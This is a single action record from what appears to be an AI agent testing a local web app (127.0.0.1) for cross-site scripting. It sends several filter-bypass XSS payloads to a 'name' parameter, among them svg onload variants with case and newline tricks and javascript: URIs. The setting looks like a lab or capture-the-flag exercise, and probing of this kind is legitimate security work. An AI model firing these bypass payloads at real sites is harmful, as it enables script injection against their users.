# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试SVG变体触发500边界及替代XSS向量绕过过滤","directly_call_identifier":"probe_svg_500_and_alternative_bypass","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32787","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=%3Csvg%2Fonload%3Dalert(%27XSS%27)%3E\n/page?name=%3CSVG%20ONLOAD%3Dalert(%27XSS%27)%3E\n/page?name=%3Csvg%0Aonload%3Dalert(%27XSS%27)%3E\n/page?name=javascript:alert(%27XSS%27)\n/page?name=%3Ca%20href%3D%22javascript:alert(%27XSS%27)%22%3Eclick%3C%2Fa%3E\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10}}
```

